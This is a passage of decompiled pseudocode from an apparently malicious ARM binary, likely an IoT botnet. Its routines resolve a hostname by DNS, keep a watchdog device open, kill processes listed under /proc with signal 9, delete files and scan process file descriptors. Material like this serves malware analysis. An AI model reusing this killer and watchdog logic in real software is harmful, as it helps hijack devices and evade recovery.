            local_14f8 = (undefined1)((uint)local_14f4 >> 8);
            iVar16 = iVar2 + 1;
            iVar3 = iVar2 + 2;
            iVar11 = iVar2 + 3;
            iVar15 = iVar2 + 4;
          }
          else {
            local_14f4 = iVar2 + 5;
            local_14f8 = (undefined1)((uint)local_14f4 >> 8);
            iVar3 = iVar2 + 2;
            iVar11 = iVar2 + 3;
            iVar15 = iVar2 + 4;
          }
          goto LAB_0001f200;
        }
        if (iVar11 - 1U < 0x3f) break;
        param_1 = (char *)(iVar3 + 1);
        if (*(char *)(iVar3 + 1) == '\0') goto LAB_0001f614;
      }
      *puVar13 = (char)iVar11;
      iVar2 = iVar11 + iVar16;
      FUN_0004a5cc(iVar15,param_1);
      param_1 = (char *)(iVar3 + 1);
      iVar16 = iVar2 + 1;
    } while (*(char *)(iVar3 + 1) != '\0');
LAB_0001f614:
    local_14f4 = iVar2 + 5;
    local_14f8 = (undefined1)((uint)local_14f4 >> 8);
    iVar3 = iVar2 + 2;
    iVar11 = iVar2 + 3;
    iVar15 = iVar2 + 4;
  }
LAB_0001f200:
  puVar17 = (undefined4 *)(DAT_0001f76c + 0x1f210);
  *(undefined1 *)((int)&local_1434 + iVar2) = 0;
  *(undefined1 *)((int)&local_1434 + iVar16) = 0;
  *(undefined1 *)((int)&local_1434 + iVar3) = 1;
  *(undefined1 *)((int)&local_1434 + iVar11) = 0;
  *(undefined1 *)((int)&local_1434 + iVar15) = 1;
  puVar12 = (undefined4 *)(DAT_0001f76c + 0x1f230);
LAB_0001f248:
  uVar4 = FUN_00048d70(2,1,0);
  if (-1 < (int)uVar4) {
    uStack_14c2 = 0;
    local_14c0 = 0;
    local_14bc = 0;
    local_14b8 = 0;
    local_14c4 = 2;
    uStack_14c2 = FUN_00046a70(DAT_0001f770);
    local_14c0 = *puVar17;
    uVar5 = FUN_00043d08(uVar4,3,0);
    FUN_00043d08(uVar4,4,uVar5 | 0x800);
    iVar3 = FUN_000464d0(uVar4,&local_14c4,0x10);
    if (-1 < iVar3) {
LAB_0001f2dc:
      FUN_00043d08(uVar4,4,uVar5);
      iVar3 = FUN_0003010c(uVar4,puVar17[1],0);
      if (iVar3 == 0) goto LAB_0001f520;
      local_1234 = local_14f8;
      local_1233 = (undefined1)local_14f4;
      FUN_0004a5cc(auStack_1232,&local_1434,local_14f4);
      iVar11 = FUN_000301a8(iVar3,&local_1234,iVar2 + 7);
      if (-1 < iVar11) {
        iVar11 = 0;
        while (iVar15 = FUN_000301b8(iVar3,local_1030 + iVar11,0x1000 - iVar11), 0 < iVar15) {
          iVar11 = iVar11 + iVar15;
          if (0 < iVar11 + -3) {
            pbVar6 = local_1030;
            iVar15 = 0;
            do {
              iVar14 = iVar15 + 2;
              iVar16 = iVar15 + 1;
              if ((pbVar6[2] == 0x12) && (pbVar6[3] == 0x34)) {
                uVar5 = (uint)CONCAT11(*pbVar6,pbVar6[1]);
                if ((uVar5 != 0) && ((int)(uVar5 + iVar14) <= iVar11)) {
                  if ((uVar5 < 0xc) ||
                     (uVar1 = (uint)(*(ushort *)(local_1030 + iVar15 + 8) >> 8) |
                              (*(ushort *)(local_1030 + iVar15 + 8) & 0xff) << 8, uVar1 == 0))
                  goto LAB_0001f518;
                  if (uVar5 != 0xc) {
                    iVar15 = 0xc;
                    goto LAB_0001f41c;
                  }
                  iVar11 = 0x10;
                  goto LAB_0001f43c;
                }
              }
              pbVar6 = pbVar6 + 1;
              iVar15 = iVar16;
            } while (iVar11 + -3 != iVar16);
          }
          if (0xfff < iVar11) break;
        }
      }
      goto LAB_0001f518;
    }
    piVar9 = (int *)FUN_00043ca4();
    if (*piVar9 == 0x73) {
      uStack_14d8 = DAT_0001f758;
      local_14d0 = DAT_0001f760;
      uVar10 = FUN_0004acb0(auStack_14b4,0,0x80);
      auStack_14b4[uVar4 >> 5] = 1 << (uVar4 & 0x1f);
      iVar3 = FUN_00049130(uVar4 + 1,0,uVar10,0,&uStack_14d8);
      if (0 < iVar3) {
        if ((auStack_14b4[uVar4 >> 5] >> (uVar4 & 0x1f) & 1) == 0) {
          FUN_0004d814(uVar4);
          goto LAB_0001f528;
        }
        goto LAB_0001f2dc;
      }
    }
    goto LAB_0001f520;
  }
  goto LAB_0001f528;
  while( true ) {
    if ((uVar7 & 0xc0) == 0xc0) {
      iVar11 = iVar15 + 2;
      if ((iVar11 < (int)uVar5) && (local_1030[iVar11 + iVar14] == 0)) goto LAB_0001f438;
      iVar11 = iVar15 + 6;
      goto LAB_0001f43c;
    }
    iVar15 = iVar15 + uVar7 + 1;
    if ((int)uVar5 <= iVar15) break;
LAB_0001f41c:
    uVar7 = (uint)local_1030[iVar15 + iVar14];
    if (uVar7 == 0) {
      iVar11 = iVar15;
      if (iVar15 < (int)uVar5) {
LAB_0001f438:
        iVar11 = iVar11 + 5;
        goto LAB_0001f43c;
      }
      break;
    }
  }
  iVar11 = iVar15 + 4;
LAB_0001f43c:
  uVar7 = 0;
  do {
    iVar15 = iVar11 + 10;
    if ((int)uVar5 <= iVar15) break;
    uVar8 = (uint)local_1030[iVar11 + iVar14];
    if ((uVar8 & 0xc0) == 0xc0) {
      iVar15 = iVar11 + 0xc;
      iVar11 = iVar11 + 2;
    }
    else if (iVar11 < (int)uVar5) {
      while( true ) {
        if (uVar8 == 0) break;
        if ((uVar8 & 0xc0) == 0xc0) {
          iVar16 = iVar11 + 2;
          if ((iVar16 < (int)uVar5) && (local_1030[iVar16 + iVar14] == 0)) goto LAB_0001f508;
          iVar15 = iVar11 + 0xc;
          iVar11 = iVar16;
          goto joined_r0x0001f514;
        }
        iVar11 = iVar11 + uVar8 + 1;
        if ((int)uVar5 <= iVar11) goto LAB_0001f640;
        uVar8 = (uint)local_1030[iVar11 + iVar14];
      }
      iVar16 = iVar11;
      if (iVar11 < (int)uVar5) {
LAB_0001f508:
        iVar15 = iVar16 + 0xb;
        iVar11 = iVar16 + 1;
      }
      else {
LAB_0001f640:
        iVar15 = iVar11 + 10;
      }
    }
joined_r0x0001f514:
    if ((int)uVar5 < iVar15) break;
    iVar16 = iVar11 + iVar14;
    uVar8 = (uint)CONCAT11(local_1030[iVar16 + 8],local_1030[iVar16 + 9]);
    if (CONCAT11(local_1030[iVar11 + iVar14],local_1030[iVar16 + 1]) == 1 &&
        (CONCAT11(local_1030[iVar16 + 2],local_1030[iVar16 + 3]) == 1 && uVar8 == 4)) {
      if (iVar11 + 0xe <= (int)uVar5) {
        FUN_0004a5cc(param_2,local_1030 + iVar11 + 10 + iVar14,4);
        FUN_000301fc(iVar3);
        FUN_0004d814(uVar4);
        return 0;
      }
      break;
    }
    uVar7 = uVar7 + 1;
    iVar11 = uVar8 + iVar15;
  } while (uVar1 != uVar7);
LAB_0001f518:
  FUN_000301fc(iVar3);
LAB_0001f520:
  FUN_0004d814(uVar4);
LAB_0001f528:
  puVar17 = puVar17 + 2;
  if (puVar17 == puVar12) {
    return 0xffffffff;
  }
  goto LAB_0001f248;
}

// ---------------------------------------------------------
// Function: FUN_0001f774 @ 0001f774
// ---------------------------------------------------------

undefined4 FUN_0001f774(undefined4 param_1,int param_2)

{
  char cVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  char *pcVar5;
  int iVar7;
  undefined1 auStack_258 [64];
  undefined1 auStack_218 [512];
  char *pcVar6;
  
  iVar7 = DAT_0001f91c + 0x1f7a0;
  FUN_0004a214(auStack_258,0x40,DAT_0001f918 + 0x1f794,param_1);
  iVar2 = FUN_00049ea4(auStack_258,iVar7);
  if (iVar2 == 0) {
    FUN_0004a214(auStack_258,0x40,DAT_0001f920 + 0x1f84c,param_1);
    iVar2 = FUN_00049ea4(auStack_258,iVar7);
    if (iVar2 != 0) {
      iVar7 = FUN_00049f50(auStack_218,1,DAT_0001f924,iVar2);
      FUN_00049b0c(iVar2);
      if (iVar7 != 0) {
        auStack_218[iVar7] = 0;
        iVar2 = FUN_0004adec(auStack_218,0x28);
        uVar4 = FUN_0004b150(auStack_218,0x29);
        if ((uVar4 != 0 && iVar2 != 0) && (iVar2 + 1U < uVar4)) {
          uVar4 = (uVar4 - iVar2) - 1;
          if (0x3e < uVar4) {
            uVar4 = 0x3f;
          }
          FUN_0004a5cc(param_2,iVar2 + 1U,uVar4);
          *(undefined1 *)(param_2 + uVar4) = 0;
          return 0;
        }
      }
    }
    return 0xffffffff;
  }
  iVar7 = FUN_00049d3c(param_2,0x40,iVar2);
  if (iVar7 == 0) {
    FUN_00049b0c(iVar2);
    uVar3 = 0xffffffff;
  }
  else {
    FUN_00049b0c(iVar2);
    iVar2 = FUN_0004b000(param_2);
    if (iVar2 != 0) {
      pcVar6 = (char *)(param_2 + iVar2 + -1);
      do {
        pcVar5 = pcVar6 + -1;
        cVar1 = *pcVar6;
        if (cVar1 != ' ' && (cVar1 != '\r' && cVar1 != '\n')) break;
        *pcVar6 = '\0';
        pcVar6 = pcVar5;
      } while (pcVar5 + (1 - param_2) != (char *)0x0);
    }
    uVar3 = 0;
  }
  return uVar3;
}

// ---------------------------------------------------------
// Function: FUN_0001f928 @ 0001f928
// ---------------------------------------------------------

undefined4 FUN_0001f928(void)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int *piVar6;
  int iVar7;
  int iVar8;
  undefined8 uVar9;
  undefined4 local_a4;
  undefined1 auStack_a0 [128];
  
  uVar1 = DAT_0001fb18;
  piVar6 = (int *)(DAT_0001fb10 + 0x1f948);
  iVar2 = DAT_0001fb14 + 0x1f94c;
  local_a4 = 0x3c;
  do {
    iVar2 = FUN_00043e78(iVar2,uVar1);
    if (-1 < iVar2) goto LAB_0001f96c;
    piVar6 = piVar6 + 1;
    iVar2 = *piVar6;
  } while (iVar2 != 0);
  uVar9 = FUN_00043918(DAT_0001fb40 + 0x1fa54);
  uVar1 = DAT_0001fb18;
  uVar5 = (undefined4)((ulonglong)uVar9 >> 0x20);
  iVar7 = (int)uVar9;
  if (iVar7 != 0) {
    iVar8 = DAT_0001fb44 + 0x1fa70;
    iVar3 = DAT_0001fb48 + 0x1fa74;
    do {
      do {
        iVar2 = FUN_00043960(iVar7,uVar5);
        if (iVar2 == 0) {
          FUN_000438f4(iVar7,iVar8,8);
          return 0;
        }
        iVar4 = FUN_0004b098(iVar2 + 0x13);
        uVar5 = 0x80;
      } while ((iVar4 != 0) &&
              (((*(char *)(iVar2 + 0x13) != 'w' || (*(char *)(iVar2 + 0x14) != 'd')) ||
               (*(char *)(iVar2 + 0x15) != 't'))));
      FUN_0004a214(auStack_a0,0x80,iVar3,iVar2 + 0x13);
      uVar9 = FUN_00043e78(auStack_a0,uVar1);
      uVar5 = (undefined4)((ulonglong)uVar9 >> 0x20);
      iVar2 = (int)uVar9;
    } while (iVar2 < 0);
    FUN_000438f4(iVar7);
LAB_0001f96c:
    uVar1 = DAT_0001fb20;
    *(int *)(DAT_0001fb1c + 0x1f97c) = iVar2;
    FUN_000460c0(iVar2,uVar1,&local_a4);
    uVar1 = DAT_0001fb30;
    if (*(int *)(DAT_0001fb24 + 0x1f994) != 0) {
      iVar7 = DAT_0001fb28 + 0x1f9b0;
      iVar8 = DAT_0001fb2c + 0x1f9b4;
      do {
        iVar3 = FUN_000460c0(iVar2,uVar1,0);
        if ((iVar3 != 0) && (iVar3 = FUN_0004db68(iVar2,iVar7,1), iVar3 < 1)) {
          FUN_0004db68(iVar2,iVar8,1);
        }
        FUN_0004dac0(5);
      } while (*(int *)(DAT_0001fb34 + 0x1fa08) != 0);
    }
    iVar7 = DAT_0001fb3c;
    *(undefined4 *)(DAT_0001fb38 + 0x1fa20) = 0xffffffff;
    FUN_0004db68(iVar2,iVar7 + 0x1fa2c,1);
    FUN_0004d814(iVar2);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001fb4c @ 0001fb4c
// ---------------------------------------------------------

void FUN_0001fb4c(void)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  uint extraout_r3;
  uint uVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  bool bVar12;
  bool bVar13;
  int local_2a8;
  ushort local_2a4;
  char local_2a2;
  undefined1 auStack_268 [64];
  undefined1 auStack_228 [516];
  
  iVar2 = FUN_0004d8b4();
  iVar3 = FUN_0004d8c4();
  iVar8 = *(int *)(DAT_0001ffd0 + 0x1fb6c);
  do {
    if (iVar8 == 0) {
      return;
    }
    iVar8 = FUN_00043918(DAT_0001ffdc + 0x1fbb8);
    uVar1 = DAT_0001ffe0;
    if (iVar8 != 0) {
LAB_0001fbc4:
      iVar4 = FUN_00043960(iVar8);
      if (iVar4 != 0) {
        while (uVar9 = (uint)*(byte *)(iVar4 + 0x13), uVar9 != 0) {
          pbVar5 = (byte *)(iVar4 + 0x13);
          do {
            if (9 < uVar9 - 0x30) goto LAB_0001fbc4;
            pbVar5 = pbVar5 + 1;
            uVar9 = (uint)*pbVar5;
          } while (uVar9 != 0);
          iVar6 = FUN_0004a484();
          bVar13 = SBORROW4(iVar2,iVar6);
          iVar4 = iVar2 - iVar6;
          bVar12 = iVar2 == iVar6;
          if (!bVar12) {
            bVar13 = SBORROW4(iVar6,1);
            iVar4 = iVar6 + -1;
          }
          uVar9 = extraout_r3;
          if ((bVar12 || iVar6 == 1) || iVar4 < 0 != bVar13) {
            uVar9 = 1;
          }
          if ((!bVar12 && iVar6 != 1) && iVar4 < 0 == bVar13) {
            uVar9 = 0;
          }
          if (iVar3 == iVar6) {
            uVar9 = uVar9 | 1;
          }
          if ((uVar9 != 0) ||
             (((iVar4 = *(int *)(DAT_0001ffe4 + 0x1fc34), 0 < iVar4 ||
               (iVar4 = FUN_0004d8d4(0), 0 < iVar4)) &&
              (iVar7 = FUN_0004d8d4(iVar6), iVar7 == iVar4)))) break;
          FUN_0004a214(auStack_268,0x40,DAT_0001ffe8 + 0x1fc5c,iVar6);
          iVar4 = FUN_00049ea4(auStack_268,DAT_0001ffec + 0x1fc74);
          if (iVar4 == 0) {
LAB_0001ffc8:
            iVar4 = -1;
          }
          else {
            iVar7 = FUN_00049f50(auStack_228,1,DAT_0001fff0);
            FUN_00049b0c(iVar4);
            if (iVar7 == 0) goto LAB_0001ffc8;
            auStack_228[iVar7] = 0;
            iVar4 = FUN_0004b150(auStack_228,0x29);
            if (iVar4 == 0) goto LAB_0001ffc8;
            iVar4 = FUN_0004a484(iVar4 + 2);
          }
          if (iVar2 == iVar4) break;
          iVar4 = FUN_0001f774(iVar6,&local_2a8);
          if ((iVar4 != 0) ||
             (((((local_2a8 != DAT_0001fff4 || ((char)local_2a4 != '\0')) &&
                ((local_2a8 != DAT_0001fff8 || ((char)local_2a4 != '\0')))) &&
               ((local_2a8 != DAT_0001fffc || ((char)local_2a4 != '\0')))) &&
              ((local_2a8 != DAT_00020000 || ((local_2a4 != uVar1 || (local_2a2 != '\0')))))))) {
            FUN_0004a214(auStack_268,0x40,DAT_00020004 + 0x1fd48,iVar6);
            iVar4 = FUN_00043e78(auStack_268,0);
            if (iVar4 < 0) break;
            iVar7 = FUN_0004d998(iVar4,auStack_228,DAT_0001fff0);
            FUN_0004d814(iVar4);
            if (iVar7 < 1) break;
            auStack_228[iVar7] = 0;
            iVar4 = FUN_0004b150(auStack_228,0x2f);
            puVar10 = auStack_228;
            if (iVar4 != 0) {
              puVar10 = (undefined1 *)(iVar4 + 1);
            }
            iVar4 = FUN_0004aee4(puVar10,DAT_00020008 + 0x1fdb0);
            if ((((iVar4 != 0) && (iVar4 = FUN_0004aee4(puVar10,DAT_0002000c + 0x1fdd8), iVar4 != 0)
                 ) && (iVar4 = FUN_0004aee4(puVar10,DAT_00020010 + 0x1fdf0), iVar4 != 0)) &&
               (iVar4 = FUN_0004aee4(puVar10,DAT_00020014 + 0x1fe08), iVar4 != 0)) {
              iVar4 = FUN_0004b000(puVar10);
              if (((DAT_00020018 < puVar10 + (iVar4 - (int)auStack_228)) ||
                  (iVar7 = FUN_0004aee4(puVar10,DAT_0002001c + 0x1fe40), iVar7 != 0)) ||
                 (puVar11 = puVar10 + iVar4 + 1, puVar10[iVar4 + 1] == '\0')) break;
              iVar4 = FUN_0004b150(puVar11,0x2f);
              if (iVar4 != 0) {
                puVar11 = (undefined1 *)(iVar4 + 1);
              }
              iVar4 = FUN_0004aee4(puVar11,DAT_00020020 + 0x1fe74);
              if (((iVar4 != 0) &&
                  (iVar4 = FUN_0004aee4(puVar11,DAT_00020024 + 0x1fe98), iVar4 != 0)) &&
                 ((iVar4 = FUN_0004aee4(puVar11,DAT_00020028 + 0x1feb0), iVar4 != 0 &&
                  (iVar4 = FUN_0004aee4(puVar11,DAT_0002002c + 0x1fec8), iVar4 != 0)))) break;
            }
          }
          FUN_00049304(iVar6,9);
          iVar4 = FUN_00043960(iVar8);
          if (iVar4 == 0) goto LAB_0001feec;
        }
        goto LAB_0001fbc4;
      }
LAB_0001feec:
      FUN_000438f4(iVar8);
    }
    if (-1 < *(int *)(DAT_0001ffd4 + 0x1fb88)) {
      iVar4 = *(int *)(DAT_0001ffd4 + 0x1fb88);
      iVar8 = FUN_000460c0(iVar4,DAT_00020030,0);
      if ((iVar8 != 0) && (iVar8 = FUN_0004db68(iVar4,DAT_00020034 + 0x1ff24,1), iVar8 < 1)) {
        FUN_0004db68(iVar4,DAT_00020038 + 0x1ff40,1);
      }
    }
    FUN_0004dac0(1);
    iVar8 = *(int *)(DAT_0001ffd8 + 0x1fba4);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00020064 @ 00020064
// ---------------------------------------------------------

void FUN_00020064(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  byte *pbVar8;
  int iVar9;
  int *piVar10;
  uint uVar11;
  int local_68;
  undefined4 local_64;
  short local_60;
  
  piVar10 = (int *)(DAT_00020268 + 0x20078);
  *(undefined4 *)(DAT_00020264 + 0x20074) = 1;
  if (*piVar10 == 0) {
    iVar6 = FUN_00043918(DAT_00020270 + 0x200c8);
    uVar4 = DAT_00020284;
    iVar3 = DAT_00020280;
    iVar2 = DAT_0002027c;
    iVar1 = DAT_00020278;
    iVar5 = DAT_00020274;
    if (iVar6 == 0) {
LAB_00020228:
      iVar5 = DAT_00020290;
      *(undefined4 *)(DAT_0002028c + 0x2023c) = 1;
      iVar5 = FUN_0004c0b8(&local_68,0,iVar5 + 0x20248);
      if (iVar5 == 0) {
        FUN_0004c668(local_68);
      }
    }
    else {
LAB_000200ec:
      do {
        do {
          iVar7 = FUN_00043960(iVar6);
          if (iVar7 == 0) {
            FUN_000438f4(iVar6);
            goto LAB_00020228;
          }
          uVar11 = (uint)*(byte *)(iVar7 + 0x13);
        } while (uVar11 == 0);
        pbVar8 = (byte *)(iVar7 + 0x13);
        do {
          if (9 < uVar11 - 0x30) goto LAB_000200ec;
          pbVar8 = pbVar8 + 1;
          uVar11 = (uint)*pbVar8;
        } while (uVar11 != 0);
        iVar7 = FUN_0004a484();
        iVar9 = FUN_0004d8b4();
      } while (((iVar7 == iVar9) || (iVar7 = FUN_0001f774(iVar7,&local_68), iVar7 != 0)) ||
              (((local_68 != iVar5 || ((local_64 != uVar4 || (local_60 != 100)))) &&
               (((local_68 != iVar1 || ((local_64 & 0xff) != 0)) &&
                ((((local_68 != iVar2 || ((local_64 & 0xffff) != DAT_00020288)) ||
                  (local_64._2_1_ != '\0')) &&
                 ((((local_68 != iVar5 || (local_64 != uVar4)) || ((char)local_60 != '\0')) &&
                  (local_68 != iVar3))))))))));
      FUN_000438f4(iVar6);
    }
  }
  iVar5 = FUN_0004c0b8(&local_68,0,DAT_0002026c + 0x200a4);
  if (iVar5 == 0) {
    FUN_0004c668(local_68);
    return;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00020294 @ 00020294
// ---------------------------------------------------------

void FUN_00020294(void)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)(DAT_000202b8 + 0x202ac);
  *(undefined4 *)(DAT_000202b4 + 0x202a8) = 0;
  *puVar1 = 0;
  return;
}

// ---------------------------------------------------------
// Function: FUN_000202dc @ 000202dc
// ---------------------------------------------------------

void FUN_000202dc(undefined4 param_1,undefined4 param_2,uint param_3,uint param_4)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint local_28;
  uint local_24;
  uint local_20;
  uint local_1c;
  
  iVar2 = FUN_00045e60(param_1,&local_28);
  if ((iVar2 == 0) &&
     ((uVar3 = 0, local_24 <= param_4 && (uint)(param_3 <= local_28) <= local_24 - param_4 ||
      (local_1c <= param_4 && (uint)(param_3 <= local_20) <= local_1c - param_4)))) {
    do {
      uVar4 = param_3 >> (uVar3 & 0xff) | param_4 << (0x20 - uVar3 & 0xff) |
              param_4 >> (uVar3 - 0x20 & 0xff);
      uVar1 = param_4 >> (uVar3 & 0xff);
      uVar3 = uVar3 + 1;
      if (uVar1 == 0 && (0xfff < uVar4) <= uVar1) break;
      local_28 = uVar4;
      local_24 = uVar1;
      local_20 = uVar4;
      local_1c = uVar1;
      iVar2 = FUN_000462ac(param_1,&local_28);
      if (iVar2 == 0) {
        return;
      }
      iVar2 = FUN_00045e60(param_1,&local_28);
      if (iVar2 != 0) {
        return;
      }
    } while (uVar3 != 0x20);
    if ((local_1c != 0xffffffff || local_20 != 0xffffffff) &&
       (local_24 <= local_1c && (uint)(local_20 <= local_28) <= local_24 - local_1c)) {
      local_28 = local_20;
      local_24 = local_1c;
      FUN_000462ac(param_1,&local_28);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000203d4 @ 000203d4
// ---------------------------------------------------------

void FUN_000203d4(undefined4 param_1)

{
  int iVar1;
  uint local_20;
  uint uStack_1c;
  uint local_18;
  uint local_14;
  
  iVar1 = FUN_00045e60(param_1,&local_20);
  if ((iVar1 == 0) && ((uStack_1c & local_14) != 0xffffffff || (local_20 & local_18) != 0xffffffff))
  {
    local_20 = 0xffffffff;
    uStack_1c = 0xffffffff;
    local_18 = 0xffffffff;
    local_14 = -1;
    iVar1 = FUN_000462ac(param_1,&local_20);
    if ((iVar1 != 0) &&
       ((iVar1 = FUN_00045e60(param_1,&local_20), iVar1 == 0 &&
        (local_14 != -1 || local_18 != 0xffffffff)))) {
      local_20 = local_18;
      uStack_1c = local_14;
      FUN_000462ac(param_1,&local_20);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00020478 @ 00020478
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

undefined4 FUN_00020478(uint param_1,int param_2)

{
  int *piVar1;
  int iVar2;
  uint uVar3;
  int local_b0 [3];
  int local_a4;
  undefined4 local_a0;
  undefined4 uStack_9c;
  int aiStack_98 [33];
  
  piVar1 = (int *)FUN_00043ca4();
  if (*piVar1 == 0x73) {
    local_a4 = param_2 >> 0x1f;
    local_a0 = 0;
    uStack_9c = 0;
    local_b0[2] = param_2;
    FUN_0004acb0(aiStack_98,0,0x80);
    aiStack_98[param_1 >> 5] = 1 << (param_1 & 0x1f);
    iVar2 = FUN_00049130(param_1 + 1,0,aiStack_98,0,local_b0 + 2);
    if (0 < iVar2) {
      local_b0[1] = 4;
      FUN_00046964(param_1,1,4,local_b0,local_b0 + 1);
      if (local_b0[0] == 0) {
        uVar3 = FUN_00043d08(param_1,3,0);
        FUN_00043d08(param_1,4,uVar3 & 0xfffff7ff);
        return 0;
      }
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_00020568 @ 00020568
// ---------------------------------------------------------

void FUN_00020568(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = FUN_00043e78(param_1,1);
  if (iVar1 < 0) {
    return;
  }
  uVar2 = FUN_0004b000(param_2);
  FUN_0004db68(iVar1,param_2,uVar2);
  FUN_0004d814(iVar1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000205a4 @ 000205a4
// ---------------------------------------------------------

void FUN_000205a4(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  int iVar8;
  undefined4 auStack_20d0 [4];
  undefined4 auStack_20c0 [4];
  uint local_20b0;
  undefined1 auStack_2028 [4096];
  undefined1 auStack_1028 [4100];
  undefined4 *puVar7;
  
  iVar1 = FUN_0004d9cc(DAT_00020718 + 0x205c4,auStack_2028,DAT_0002071c);
  if (iVar1 != -1) {
    auStack_2028[iVar1] = 0;
    auStack_20d0[0] = *(undefined4 *)(DAT_00020720 + 0x205e0);
    auStack_20d0[1] = *(undefined4 *)(DAT_00020720 + 0x205e4);
    auStack_20d0[2] = *(undefined4 *)(DAT_00020720 + 0x205e8);
    auStack_20d0[3] = *(undefined4 *)(DAT_00020720 + 0x205ec);
    iVar8 = DAT_00020724 + 0x20600;
    iVar1 = DAT_00020728 + 0x20604;
    puVar6 = auStack_20d0;
    do {
      puVar7 = puVar6 + 1;
      uVar5 = *puVar6;
      iVar2 = FUN_00043918(uVar5);
      if (iVar2 != 0) {
LAB_0002062c:
        iVar3 = FUN_00043960(iVar2);
        if (iVar3 != 0) {
          while (((*(char *)(iVar3 + 0x13) != '.' || (*(char *)(iVar3 + 0x14) != '\0')) &&
                 ((*(char *)(iVar3 + 0x13) != '.' ||
                  ((*(char *)(iVar3 + 0x14) != '.' || (*(char *)(iVar3 + 0x15) != '\0'))))))) {
            FUN_0004a214(auStack_1028,0x1000,iVar8,uVar5,iVar3 + 0x13);
            iVar4 = FUN_0004986c(auStack_1028,auStack_20c0);
            if ((iVar4 != 0) ||
               ((((local_20b0 & 0xf000) != 0x8000 ||
                 (iVar4 = FUN_0004aee4(auStack_1028,auStack_2028), iVar4 == 0)) ||
                (iVar3 = FUN_0004aee4(iVar3 + 0x13,iVar1), iVar3 == 0)))) break;
            FUN_0004db00(auStack_1028);
            iVar3 = FUN_00043960(iVar2);
            if (iVar3 == 0) goto LAB_000206f8;
          }
          goto LAB_0002062c;
        }
LAB_000206f8:
        FUN_000438f4(iVar2);
      }
      puVar6 = puVar7;
    } while (puVar7 != auStack_20c0);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0002072c @ 0002072c
// ---------------------------------------------------------

undefined4 FUN_0002072c(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  undefined8 uVar8;
  undefined1 auStack_10e8 [64];
  undefined1 auStack_10a8 [128];
  int local_1028 [3];
  char local_101c;
  
  iVar2 = FUN_00043918(DAT_000208b4 + 0x20744);
  iVar1 = DAT_000208bc;
  if (iVar2 == 0) {
    return 0;
  }
  iVar7 = DAT_000208b8 + 0x20760;
  do {
    iVar3 = FUN_00043960(iVar2);
    while( true ) {
      if (iVar3 == 0) {
        FUN_000438f4(iVar2);
        return 0;
      }
      if (9 < *(byte *)(iVar3 + 0x13) - 0x30) break;
      FUN_0004a214(auStack_10e8,0x40,iVar7,iVar3 + 0x13);
      uVar8 = FUN_00043918(auStack_10e8);
      uVar6 = (undefined4)((ulonglong)uVar8 >> 0x20);
      iVar4 = (int)uVar8;
      if (iVar4 == 0) break;
      while( true ) {
        iVar5 = FUN_00043960(iVar4,uVar6);
        uVar6 = 0x80;
        if (iVar5 == 0) break;
        if (*(char *)(iVar5 + 0x13) != '.') {
          FUN_0004a214(auStack_10a8);
          uVar8 = FUN_0004d9cc(auStack_10a8,local_1028,DAT_000208c4);
          uVar6 = (undefined4)((ulonglong)uVar8 >> 0x20);
          if ((((0 < (int)uVar8) &&
               (*(undefined1 *)((int)local_1028 + (int)uVar8) = 0, local_1028[0] == iVar1)) &&
              (local_1028[1] == DAT_000208c8)) &&
             ((local_1028[2] == DAT_000208c8 + -0x4fd0ecc && (local_101c == 'g')))) {
            uVar6 = FUN_0004a484(iVar3 + 0x13);
            FUN_000438f4(iVar4);
            FUN_000438f4(iVar2);
            return uVar6;
          }
        }
      }
      FUN_000438f4(iVar4,0x80,DAT_000208c0 + 0x207c4,auStack_10e8);
      iVar3 = FUN_00043960(iVar2);
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_000208cc @ 000208cc
// ---------------------------------------------------------

undefined4 FUN_000208cc(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  undefined1 auStack_1010 [4096];
  
  uVar3 = *(undefined4 *)(DAT_0002098c + 0x208e4);
  uVar1 = FUN_0004d8b4();
  iVar2 = FUN_0004d7e4(0);
  uVar4 = *(uint *)(DAT_00020990 + 0x20910);
  *(uint *)(DAT_00020990 + 0x20910) = uVar4 + 1;
  iVar2 = FUN_0004a214(auStack_1010,0x1000,uVar3,param_1,uVar1,(uVar4 & 0xff) + iVar2);
  if ((iVar2 - 1U <= DAT_00020994) && (iVar2 = FUN_00043e78(auStack_1010,0xc1,0x1c0), -1 < iVar2)) {
    FUN_0004d814();
    FUN_0004db00(auStack_1010);
    return 1;
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00020998 @ 00020998
// ---------------------------------------------------------

int FUN_00020998(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  byte *pbVar3;
  byte bVar4;
  undefined1 auStack_250 [64];
  undefined1 auStack_210 [512];
  
  FUN_0004a214(auStack_250,0x40,DAT_00020a74 + 0x209b4,param_1);
  iVar1 = FUN_00043e78(auStack_250,0);
  if (-1 < iVar1) {
    iVar2 = FUN_0004d998(iVar1,auStack_210,DAT_00020a78);
    FUN_0004d814(iVar1);
    if (0 < iVar2) {
      auStack_210[iVar2] = 0;
      iVar1 = FUN_0004b150(auStack_210,0x29);
      if (iVar1 != 0) {
